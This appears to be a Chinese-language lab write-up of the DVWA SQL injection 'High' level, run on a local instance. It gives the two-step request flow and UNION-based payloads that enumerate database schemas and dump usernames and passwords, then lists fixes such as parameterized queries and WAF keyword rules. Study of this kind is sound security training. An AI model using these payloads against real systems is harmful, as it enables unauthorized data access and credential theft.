# DVWA SQL 注入 High

# 环境
http://127.0.0.1/dvwa/vulnerabilities/sqli/

# 请求

High 是两步：先把 payload POST 到 `session-input.php`，再 GET `sqli/` 看结果。

```http
POST /vulnerabilities/sqli/session-input.php HTTP/1.1
Host: dvwa
Cookie: PHPSESSID=xxx; security=high
Content-Type: application/x-www-form-urlencoded

id=-1' union select 1,2#&Submit=Submit
```

```http
GET /vulnerabilities/sqli/ HTTP/1.1
Host: dvwa
Cookie: PHPSESSID=xxx; security=high
```

# payload
```
1'#                                                         # 正常：闭合引号，注释掉 LIMIT 1
-1' union select 1,2#                                       # 负 id 让原查询无结果，确认回显位
-1' union select (select group_concat(schema_name) from information_schema.schemata),2#        # 子查询把多行聚成一个值
-1' union select (select group_concat(table_name) from information_schema.tables where table_schema="pikachu"),2#        # 你的数据在 pikachu 库
-1' union select (select group_concat(column_name) from information_schema.columns where table_schema="pikachu" and table_name="users"),2#
-1' union select group_concat(user),group_concat(password) from pikachu.users#
```


# 关键响应
```
column_name
user_id
first_name
last_name
user
password
avatar
```

# 总结

- **LIMIT 绕过**：High 的查询末尾有 `LIMIT 1`，用 `#` 或 `-- `（两个横杠加一个空格）注释掉。
- **两步提交**：High 先用 POST `session-input.php` 把 `id` 存进 session，再请求 `sqli/` 看结果；sqlmap 直接扫 `sqli/` 可能拿不到参数，需要手工两步或用 `--second-url`。
- **库名**：你的数据放在 `pikachu` 库，所以 `table_schema="pikachu"`，最终 dump 用 `pikachu.users`。


# 修复建议

1. **参数化查询**：把 `user_id = '$id'` 这类拼接改成预编译占位，id 按整数绑定；`LIMIT 1` 和 session 分离都不是防御。
2. **输入校验**：id 只允许整数，非整数直接拒绝。
3. **最小权限**：数据库账号只给业务需要的权限，不用 root，不给 DROP、FILE 等高风险权限。
4. **错误处理**：不把 SQL 报错显示给用户，详细错误只写服务器日志。
5. **WAF/日志**：拦截 `union select`、`information_schema` 等特征，作为额外一层，不能替代代码修复。
